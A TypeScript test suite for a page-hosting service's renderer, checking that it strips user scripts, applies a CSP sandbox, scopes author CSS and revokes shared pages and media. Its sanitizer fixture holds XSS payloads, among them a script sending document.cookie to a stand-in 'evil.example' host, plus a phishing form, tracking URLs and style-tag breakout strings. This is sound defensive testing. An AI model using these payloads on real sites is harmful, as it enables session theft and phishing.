import { afterAll, beforeAll, describe, expect, it } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { exportJWK, generateKeyPair, SignJWT, type JSONWebKeySet, type KeyLike } from "jose";
import { loadConfig } from "../src/config.js";
import { AuthArcanaVerifier } from "../src/auth/verifier.js";
import { PagesStore } from "../src/storage/sqlite-store.js";
import { PilotMetrics } from "../src/storage/metrics.js";
import { RenderCache } from "../src/renderer/cache.js";
import { createApiApp } from "../src/api/app.js";
import { createRendererApp } from "../src/renderer/app.js";
import { parse } from "parse5";

const TINY_PNG = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
  "base64"
);

describe("PA-04 Isolated renderer, zero-JS sanitization, curated components, and media/cache revocation", () => {
  let tmpDir: string;
  let privateKey: KeyLike;
  let localJwks: JSONWebKeySet;
  let store: PagesStore;

  beforeAll(async () => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "pages-arcana-pa04-"));
    const pair = await generateKeyPair("EdDSA", { crv: "Ed25519" });
    privateKey = pair.privateKey;
    const pubJwk = await exportJWK(pair.publicKey);
    pubJwk.kid = "render-test-key";
    pubJwk.alg = "EdDSA";
    localJwks = { keys: [pubJwk] };
  });

  afterAll(() => {
    store?.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  async function mint(sub: string, scope: string) {
    return new SignJWT({ sub, scope })
      .setProtectedHeader({ alg: "EdDSA", kid: "render-test-key" })
      .setIssuer("https://auth.arcanada.ai")
      .setAudience("pages-arcana")
      .setIssuedAt()
      .setExpirationTime("10m")
      .sign(privateKey);
  }

  function buildPair() {
    const dataDir = fs.mkdtempSync(path.join(tmpDir, "pair-"));
    const config = loadConfig({
      DATA_DIR: dataDir,
      API_ORIGIN: "http://127.0.0.1:3810",
      RENDERER_ORIGIN: "http://127.0.0.1:3811",
      PILOT_ALLOWED_SUBJECTS: "pilot-owner,pilot-other"
    });
    store = new PagesStore(config);
    const verifier = new AuthArcanaVerifier({
      issuer: config.authIssuer,
      jwksUri: config.authJwksUri,
      audience: config.authAudience,
      localJwks
    });
    const metrics = new PilotMetrics();
    const cache = new RenderCache(100);
    const api = createApiApp({ config, store, verifier, metrics, cachePurger: cache });
    const renderer = createRendererApp({ config, store, verifier, metrics, cache });
    return { api, renderer, cache, store, metrics };
  }

  it("strips user JS, event handlers, SVG, iframes, forms, and CSS exfiltration while rendering curated components safely", async () => {
    const { api, renderer } = buildPair();
    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");

    const maliciousHtml = `
      <h1>Synthetic Report</h1>
      <script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
      <img src="https://evil.example/beacon.png" onerror="alert(1)" />
      <a href="javascript:alert(2)" onclick="evil()">Click</a>
      <a href="https://arcanada.ai">Safe Link</a>
      <svg><script>alert(3)</script></svg>
      <iframe src="https://auth.arcanada.ai"></iframe>
      <form action="https://evil.example/phish"><input name="pw" /></form>
      <pa-kpi-grid columns="2">
        <pa-metric label="Uptime" value="99.9%" delta="+0.1%" tone="positive"></pa-metric>
        <pa-metric label="<script>x</script>" value="42" tone="neutral"></pa-metric>
      </pa-kpi-grid>
      <pa-callout tone="warning" title="Pilot Notice">Synthetic content only.</pa-callout>
      <pa-bar-chart title="Latency">
        <pa-bar label="p50" percent="25" display="12ms"></pa-bar>
      </pa-bar-chart>
      <pa-timeline title="Milestones">
        <pa-milestone date="2026-12-06" title="Pilot" status="done"></pa-milestone>
      </pa-timeline>
    `;
    const maliciousCss = `
      @import url("https://evil.example/a.css");
      body { background-image: url("https://evil.example/track.png"); color: #111827; }
      h1 { font-size: 28px; }
    `;

    const created = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { title: "Hardened Report", archetype: "report", html: maliciousHtml, css: maliciousCss }
      })
    ).json();

    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${created.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();

    const sharePath = `${new URL(shared.links.unlisted).pathname}?frame=1`;
    const renderRes = await renderer.inject({
      method: "GET",
      url: sharePath,
      headers: { cookie: "session_id=should_be_ignored" }
    });

    expect(renderRes.statusCode).toBe(200);
    // Strict security headers & zero cookies
    expect(renderRes.headers["set-cookie"]).toBeUndefined();
    expect(renderRes.headers["content-security-policy"]).toMatch(/script-src 'sha256-[A-Za-z0-9+/=]+'/);
    expect(renderRes.headers["content-security-policy"]).toContain("sandbox");
    const sandbox = /sandbox([^;]*)/.exec(String(renderRes.headers["content-security-policy"]))?.[1]?.trim().split(/\s+/) ?? [];
    expect(sandbox.sort()).toEqual(["allow-popups", "allow-popups-to-escape-sandbox", "allow-scripts"]);
    expect(sandbox).not.toContain("allow-same-origin");
    expect(renderRes.headers["content-security-policy"]).toContain("img-src http://127.0.0.1:3811");
    expect(renderRes.headers["x-content-type-options"]).toBe("nosniff");
    expect(renderRes.headers["x-frame-options"]).toBe("SAMEORIGIN");
    expect(renderRes.headers["cross-origin-opener-policy"]).toBe("same-origin");
    expect(renderRes.headers["cross-origin-resource-policy"]).toBe("same-origin");
    expect(renderRes.headers["referrer-policy"]).toBe("no-referrer");

    // Zero user JS / SVG / iframe / form / external tracking URLs inside .pa-user-frame
    const body = renderRes.body;
    const userSection = body.slice(body.indexOf('<div class="pa-user-frame">'));
    expect(userSection).not.toContain("<script");
    expect(body).not.toContain("onerror=");
    expect(body).not.toContain("onclick=");
    expect(body).not.toContain("javascript:");
    expect(body).not.toContain("<svg");
    expect(body).not.toContain("<iframe");
    expect(body).not.toContain("<form");
    expect(body).not.toContain("evil.example");
    // Curated components rendered & escaped
    expect(body).toContain("pa-kpi-grid pa-cols-2");
    expect(body).toContain("&lt;script&gt;x&lt;/script&gt;");
    expect(body).toContain("pa-callout pa-callout-warning");
    expect(body).toContain("pa-bar-chart");
    expect(body).toContain("pa-timeline");
    expect(body).toContain('href="https://arcanada.ai/"');
    expect(body).toContain('rel="noopener noreferrer nofollow"');
  });

  it("PA-SEC-01: author CSS never adds elements to the served document", async () => {
    const { api, renderer } = buildPair();
    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");
    const pieces = ["</sty", "</style", "le>", "x"];
    let level = [""];
    const inputs: string[] = [];
    for (let n = 1; n <= 3; n++) {
      level = level.flatMap((prefix) => pieces.map((p) => prefix + p));
      inputs.push(...level);
    }
    const css = inputs.map((s, i) => `.c${i}{color:red}${s}<i>x</i>`).join("\n");
    const created = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { title: "Embedding", archetype: "report", html: "<p>body</p>", css }
      })
    ).json();
    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${created.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();
    const res = await renderer.inject({ method: "GET", url: `${new URL(shared.links.unlisted).pathname}?frame=1` });
    expect(res.statusCode).toBe(200);
    const head = parse(res.body).childNodes.find((n: any) => n.tagName === "html")
      .childNodes.find((n: any) => n.tagName === "head");
    const headTags = head.childNodes.filter((n: any) => n.tagName).map((n: any) => n.tagName);
    expect(new Set(headTags)).toEqual(new Set(["meta", "title", "style"]));
    expect(res.body).not.toContain("<i>x</i>");
  });

  it("PA-SEC-03: the platform footer sits outside the author's container and author CSS is scoped", async () => {
    const { api, renderer } = buildPair();
    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");
    const created = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          title: "Isolation",
          archetype: "report",
          html: '<p class="pa-notice">imitation</p>',
          css: ".pa-footer{display:none}body{color:red}"
        }
      })
    ).json();
    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${created.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();
    const res = await renderer.inject({ method: "GET", url: `${new URL(shared.links.unlisted).pathname}?frame=1` });
    expect(res.statusCode).toBe(200);
    const userStart = res.body.indexOf('<div class="pa-user">');
    expect(userStart).toBeGreaterThan(0);
    // Content pages omit the old privacy notice wall and render the mandatory platform footer outside .pa-user-frame (PA-18)
    expect(res.body).not.toContain('<div class="pa-shell-foot">');
    expect(res.body).not.toContain("Rendered by Pages Arcana");
    const footerStart = res.body.indexOf('<footer class="pa-platform-footer"');
    expect(footerStart).toBeGreaterThan(userStart);
    const userBlock = res.body.slice(userStart, footerStart);
    expect(userBlock.trimEnd().endsWith("</div>")).toBe(true);
    // the user container is the only child of a platform frame, so it has no siblings to reach
    const doc = parse(res.body);
    const find = (n: any, cls: string): any =>
      n.attrs?.some((a: any) => a.name === "class" && a.value === cls)
        ? n
        : (n.childNodes ?? []).reduce((hit: any, c: any) => hit ?? find(c, cls), undefined);
    const frame = find(doc, "pa-user-frame");
    expect(frame).toBeDefined();
    const frameElements = frame.childNodes.filter((c: any) => c.tagName);
    expect(frameElements).toHaveLength(1);
    expect(frameElements[0].attrs).toContainEqual({ name: "class", value: "pa-user" });
    expect(find(frame, "pa-footer")).toBeUndefined();
    // the frame contains and clips what the author places, whatever the author sets on the container
    expect(res.body).toMatch(/\.pa-user-frame\s*\{[^}]*contain:\s*layout paint style !important/);
    expect(res.body).toMatch(/\.pa-user-frame\s*\{[^}]*overflow:\s*hidden !important/);
    expect(userBlock).not.toContain("pa-notice");
    expect(res.body).toContain(".pa-user .pa-footer{display:none}");
    expect(res.body).toContain(".pa-user{color:red}");
  });

  it("an author page background set on html/body fills the viewport, not a centred column", async () => {
    const { api, renderer } = buildPair();
    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");
    const created = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          title: "Dark",
          archetype: "report",
          html: "<p>dark page</p>",
          css: "html,body{background:#0b0b0b;color:#efefef}"
        }
      })
    ).json();
    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${created.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();
    const res = await renderer.inject({ method: "GET", url: `${new URL(shared.links.unlisted).pathname}?frame=1` });
    expect(res.statusCode).toBe(200);
    // the author's html/body background lands on the container ...
    expect(res.body).toContain(".pa-user,.pa-user{background:#0b0b0b;color:#efefef}");
    // ... and the container is full-width: the frame is a direct child of <body>, the width limit sits inside it
    const doc = parse(res.body);
    const body = doc.childNodes.find((n: any) => n.tagName === "html").childNodes.find((n: any) => n.tagName === "body");
    const bodyElements = body.childNodes.filter((c: any) => c.tagName);
    expect(bodyElements.map((e: any) => e.attrs.find((a: any) => a.name === "class")?.value)).toEqual([
      "pa-theme-input",
      "pa-theme-input",
      undefined,
      "pa-theme-bar",
      "pa-user-frame",
      "pa-platform-footer"
    ]);
    const frame = bodyElements.find((e: any) => e.attrs.find((a: any) => a.name === "class")?.value === "pa-user-frame");
    const user = frame.childNodes.find((c: any) => c.tagName);
    const inner = user.childNodes.filter((c: any) => c.tagName);
    expect(inner).toHaveLength(1);
    expect(inner[0].attrs).toContainEqual({ name: "class", value: "pa-root" });
    expect(res.body).toMatch(/\.pa-user-frame\s*\{[^}]*flex:\s*1 0 auto/);
    expect(res.body).not.toMatch(/\.pa-user-frame\s*\{[^}]*max-width/);
  });

  it("enforces immediate revocation across HTML view, bound media asset URLs, and renderer cache", async () => {
    const { api, renderer, cache } = buildPair();
    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");
    const otherToken = await mint("pilot-other", "pages:read pages:write pages:share");

    const page = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          title: "Chart with Asset",
          archetype: "infographic",
          html: '<figure><img src="assets/chart.png" alt="Chart" /></figure>',
          css: ""
        }
      })
    ).json();

    const asset = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${page.id}/assets`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          filename: "chart.png",
          mimeType: "image/png",
          contentBase64: TINY_PNG.toString("base64")
        }
      })
    ).json();

    // Private preview: owner allowed (no-store), other user denied (403)
    const ownerPriv = await renderer.inject({
      method: "GET",
      url: `/p/${page.id}`,
      headers: { authorization: `Bearer ${ownerToken}` }
    });
    expect(ownerPriv.statusCode).toBe(200);
    expect(ownerPriv.headers["cache-control"]).toContain("no-store");

    const otherPriv = await renderer.inject({
      method: "GET",
      url: `/p/${page.id}`,
      headers: { authorization: `Bearer ${otherToken}` }
    });
    expect(otherPriv.statusCode).toBe(403);

    // Enable unlisted sharing
    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${page.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();

    const sharePath = `${new URL(shared.links.unlisted).pathname}?frame=1`;
    const mediaPath = new URL(shared.assets[0].unlistedAssetUrl).pathname;

    // Fetch unlisted HTML -> 200 and cached
    const viewBefore = await renderer.inject({ method: "GET", url: sharePath });
    expect(viewBefore.statusCode).toBe(200);
    expect(viewBefore.body).toContain(mediaPath);
    expect(cache.size()).toBeGreaterThan(0);

    // Fetch bound media asset -> 200 image/png
    const mediaBefore = await renderer.inject({ method: "GET", url: mediaPath });
    expect(mediaBefore.statusCode).toBe(200);
    expect(mediaBefore.headers["content-type"]).toBe("image/png");
    expect(mediaBefore.rawPayload.equals(TINY_PNG)).toBe(true);

    // REVOKE!
    const revRes = await api.inject({
      method: "POST",
      url: `/api/v1/pages/${page.id}/revoke`,
      headers: { authorization: `Bearer ${ownerToken}` }
    });
    expect(revRes.statusCode).toBe(200);
    expect(cache.size()).toBe(0);

    // BOTH HTML and media asset IMMEDIATELY return 404 with Cache-Control: no-store
    const viewAfter = await renderer.inject({ method: "GET", url: sharePath });
    expect(viewAfter.statusCode).toBe(404);
    expect(viewAfter.headers["cache-control"]).toBe("no-store");

    const mediaAfter = await renderer.inject({ method: "GET", url: mediaPath });
    expect(mediaAfter.statusCode).toBe(404);
    expect(mediaAfter.headers["cache-control"]).toBe("no-store");

    // Even if re-shared later (epoch 2), old epoch-1 media URL remains permanently 404
    const reshared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${page.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();
    expect(reshared.revocationEpoch).toBe(2);
    const oldEpochMedia = await renderer.inject({ method: "GET", url: mediaPath });
    expect(oldEpochMedia.statusCode).toBe(404);

    // New epoch-2 media URL works
    const newMediaPath = new URL(reshared.assets[0].unlistedAssetUrl).pathname;
    expect(newMediaPath).toBe(`/a/${reshared.shortCode}/2/${asset.id}`);
    const newMediaRes = await renderer.inject({ method: "GET", url: newMediaPath });
    expect(newMediaRes.statusCode).toBe(200);
  });

  it("PA-15: serves the document of GET /:shortCode with opaque-origin CSP sandbox, /a/ assets, legacy /v/ 301 redirects, and backfills legacy SQLite rows", async () => {
    const dataDir = fs.mkdtempSync(path.join(tmpDir, "pa15-"));
    const config = loadConfig({
      DATA_DIR: dataDir,
      API_ORIGIN: "https://arcanada.page",
      RENDERER_ORIGIN: "https://arcanada.page",
      PILOT_ALLOWED_SUBJECTS: "pilot-owner"
    });
    const localStore = new PagesStore(config);
    const verifier = new AuthArcanaVerifier({
      issuer: config.authIssuer,
      jwksUri: config.authJwksUri,
      audience: config.authAudience,
      localJwks
    });
    const metrics = new PilotMetrics();
    const cache = new RenderCache(100);
    const api = createApiApp({ config, store: localStore, verifier, metrics, cachePurger: cache });
    const renderer = createRendererApp({ config, store: localStore, verifier, metrics, cache });

    const ownerToken = await mint("pilot-owner", "pages:read pages:write pages:share");
    const page = (
      await api.inject({
        method: "POST",
        url: "/api/v1/pages",
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          title: "PA-15 Root Domain Page",
          archetype: "report",
          html: '<p>Hello root domain</p><img src="assets/pic.png" alt="pic">',
          css: ""
        }
      })
    ).json();
    const asset = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${page.id}/assets`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: {
          filename: "pic.png",
          mimeType: "image/png",
          contentBase64: TINY_PNG.toString("base64")
        }
      })
    ).json();
    const shared = (
      await api.inject({
        method: "POST",
        url: `/api/v1/pages/${page.id}/share`,
        headers: { authorization: `Bearer ${ownerToken}` },
        payload: { visibility: "unlisted" }
      })
    ).json();

    expect(shared.shortCode).toMatch(/^[0-9a-zA-Z]{8}$/);
    expect(shared.shareUrl).toBe(`https://arcanada.page/${shared.shortCode}`);
    expect(shared.links.unlisted).toBe(`https://arcanada.page/${shared.shortCode}`);
    expect(shared.assets[0].unlistedAssetUrl).toBe(
      `https://arcanada.page/a/${shared.shortCode}/1/${asset.id}`
    );

    // GET /:shortCode?frame=1 -> 200 with strict hash-pinned platform theme script CSP
    const directRes = await renderer.inject({ method: "GET", url: `/${shared.shortCode}?frame=1` });
    expect(directRes.statusCode).toBe(200);
    const csp = String(directRes.headers["content-security-policy"]);
    expect(csp).toContain("sandbox allow-scripts allow-popups allow-popups-to-escape-sandbox");
    expect(csp).not.toContain("allow-same-origin");
    expect(csp).toMatch(/script-src 'sha256-[A-Za-z0-9+/=]+'/);
    expect(csp).toContain("img-src https://arcanada.page");
    expect(directRes.headers["x-robots-tag"]).toBe("noindex, nofollow");
    expect(directRes.body).toContain(`/a/${shared.shortCode}/1/${asset.id}`);

    // Invalid shortCode length/format -> 404
    const badCode = await renderer.inject({ method: "GET", url: "/not-valid-code" });
    expect(badCode.statusCode).toBe(404);

    // Legacy /v/:shareToken -> 301 https://arcanada.page/:shortCode
    const storedPage = localStore.getPageById(page.id)!;
    expect(storedPage.shareToken).toBeTruthy();
    const legacyRedirect = await renderer.inject({
      method: "GET",
      url: `/v/${storedPage.shareToken}`
    });
    expect(legacyRedirect.statusCode).toBe(301);
    expect(legacyRedirect.headers.location).toBe(`https://arcanada.page/${shared.shortCode}`);

    // Legacy /v/:shareToken/e/:epoch/assets/:assetId -> 301 https://arcanada.page/a/:shortCode/:epoch/:assetId
    const legacyAssetRedirect = await renderer.inject({
      method: "GET",
      url: `/v/${storedPage.shareToken}/e/1/assets/${asset.id}`
    });
    expect(legacyAssetRedirect.statusCode).toBe(301);
    expect(legacyAssetRedirect.headers.location).toBe(
      `https://arcanada.page/a/${shared.shortCode}/1/${asset.id}`
    );

    // Startup backfill: simulate a legacy unlisted row with NULL short_code, re-open PagesStore
    const { DatabaseSync } = await import("node:sqlite");
    localStore.close();
    const rawDb = new DatabaseSync(path.join(dataDir, "pages-arcana.db"));
    rawDb.prepare(`UPDATE pages SET short_code = NULL WHERE id = ?`).run(page.id);
    rawDb.close();

    const reopenedStore = new PagesStore(config);
    const backfilled = reopenedStore.getPageById(page.id)!;
    expect(backfilled.shortCode).toMatch(/^[0-9a-zA-Z]{8}$/);
    reopenedStore.close();
  });
});
